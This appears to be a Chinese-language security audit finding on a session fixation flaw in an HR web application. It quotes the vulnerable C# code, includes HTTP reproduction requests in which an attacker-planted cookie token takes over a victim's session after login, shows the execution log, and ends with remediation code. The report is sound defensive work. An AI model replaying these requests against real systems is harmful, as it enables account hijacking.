# M-5 会话固定（Session Fixation）

| 项 | 值 |
|---|---|
| **严重性** | Medium (CVSS 3.1 估算 6.1 — `AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`) |
| **漏洞类型** | CWE-384 会话固定 |
| **前置条件** | 能诱导受害者浏览器带上攻击者预置的 `userToken`（子域 Cookie 注入、XSS、物理接触、HTTP 响应拆分等） |
| **影响** | 受害者登录后，攻击者用自己预先知道的 token 直接获得其会话 |
| **位置** | `src_HRTL_Public/HRTL_Public/StrClass.cs:29-70`（`Set_A_Cache` 从不轮换 token） |
| **PCAP** | `pcap/M5-session-fixation.pcapng`（9.5 KB） |
| **执行日志** | `pcap/M5-session-fixation.log` |
| **重放脚本** | `probe_M5.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`StrClass.cs:29-35` —— 构造函数只负责"没有就发一个"：

```csharp
public StrClass()
{
    if (userToken.Length == 0)
    {
        httpContext.Response.Cookies.Append("userToken", Guid.NewGuid().ToString("N"));
    }
}
```

`StrClass.cs:44-69` —— `Set_A_Cache` 在写入登录身份时，**沿用请求里带来的 token**：

```csharp
string text = httpContext.Request.Headers.UserAgent.ToString();
if (!HRTL_DeviceID.Length > 0) { ... }
...
d.Add_Del_Update("INSERT INTO [HR_A_Cache]([Cookie],[UA],[Name],[Value],[EndTime])
                  VALUES('" + DBstr(userToken) + "',...)");   // ← userToken 仍是客户端传入值
```

登录成功的三个入口（`WeiXin.cs:100`、`:127`、`:208`、`:282`）都调用 `Set_A_Cache("HRTL_User", ...)`，**没有一处重新生成 `userToken` 并回写 Cookie**。

对照：安全做法是在认证成功的瞬间作废旧会话标识、签发新的随机标识（`Session.Abandon()` / 重新 `Set-Cookie`）。

## 2. 利用与证据

```http
# ① 攻击者先确定一个 token（不入库，只是选一个值）
ATTACKERFIXEDTOKEN

# ② 让受害者浏览器带上它 —— 之后受害者正常登录
POST /AJAX/WeiXin.ashx
Cookie: userToken=ATTACKERFIXEDTOKEN
User-Agent: FIX/1.0
Data={"UserName":"fixvictim","PassWord":"pw123456","Cate":"WWW"}
→ Yes

# ③ 数据库里的会话记录：token 仍是攻击者预置的那个
[('ATTACKERFIXEDTOKEN', 'FIX/1.0', 'fixvictim$,$受害者')]

# ④ 攻击者用同一 token 取身份
POST /AJAX/Data.ashx
Cookie: userToken=ATTACKERFIXEDTOKEN
User-Agent: FIX/1.0
FormName=Index&Data=M
→ 攻击者获得身份 => fixvictim / 受害者
```

执行日志：

```
-- 受害者用该 token 登录 --
Yes
-- 缓存中的会话记录 (token 仍是攻击者预置的那个) --
[('ATTACKERFIXEDTOKEN', 'FIX/1.0', 'fixvictim$,$受害者')]
-- 攻击者用同一 token 取身份 --
攻击者获得身份 => fixvictim / 受害者
```

注意 **`User-Agent` 必须一致**：`HR_A_Cache` 的匹配键是 `(Cookie, UA, Name)`，攻击者需要知道或猜到受害者的 UA（可从公开信息或一次预置请求中获知，通常很稳定）。

## 3. 前置条件说明（诚实标注）

会话固定的成立依赖"攻击者能让受害者浏览器带上特定 Cookie"。常见获取方式：

- **同站子域 Cookie 注入**（`domain=.hrtl.com.cn` 的场景）；
- **XSS**（本项目在 `wwwroot/Customers_File` 同源托管上传内容，见 C-4/C-7，具备此条件）；
- 中间人（本项目全站 HTTP，见 M-9）；
- 公共终端物理接触。

因此它不是"零前置"漏洞，但在本项目的组合环境下可达性不低。

## 4. 危害

- 攻击者获得受害者完整会话，**无需口令**；
- 会话有效期 3 天且**每次访问自动续期**（`StrClass.cs:64/88`），受害者不主动登出则攻击者长期有效；
- 受害者侧无任何感知（不像异地登录会触发告警）。

## 5. 修复

```csharp
// 认证成功时：作废旧 token，签发新 token
public async Task RotateSession(string userName, string displayName)
{
    // 1. 删除旧 token 的全部缓存行
    d.Add_Del_Update("DELETE FROM [HR_A_Cache] WHERE [Cookie]='" + DBstr(userToken) + "'");
    // 2. 生成新 token 并回写 Cookie
    string fresh = Guid.NewGuid().ToString("N");
    httpContext.Response.Cookies.Append("userToken", fresh, new CookieOptions {
        HttpOnly = true, Secure = true, SameSite = SameSiteMode.Lax,
        Expires = DateTimeOffset.UtcNow.AddDays(3)
    });
    // 3. 用新 token 建立身份
    userToken = fresh;
    await Set_A_Cache("HRTL_User", userName + "$,$" + displayName);
}
```

配套：

1. **登录、提权（`LoginTo`）、扫码换取会话、修改口令** 这四个时机都必须轮换；
2. Cookie 加 `HttpOnly; Secure; SameSite=Lax`（现状三者全无，见 M-9）；
3. 会话表增加"创建时间/最后活动时间/IP 指纹"，异常时强制失效；
4. 用 UA 作为会话键不可靠且可伪造，建议改为服务端 `SessionID` + 服务端存储。
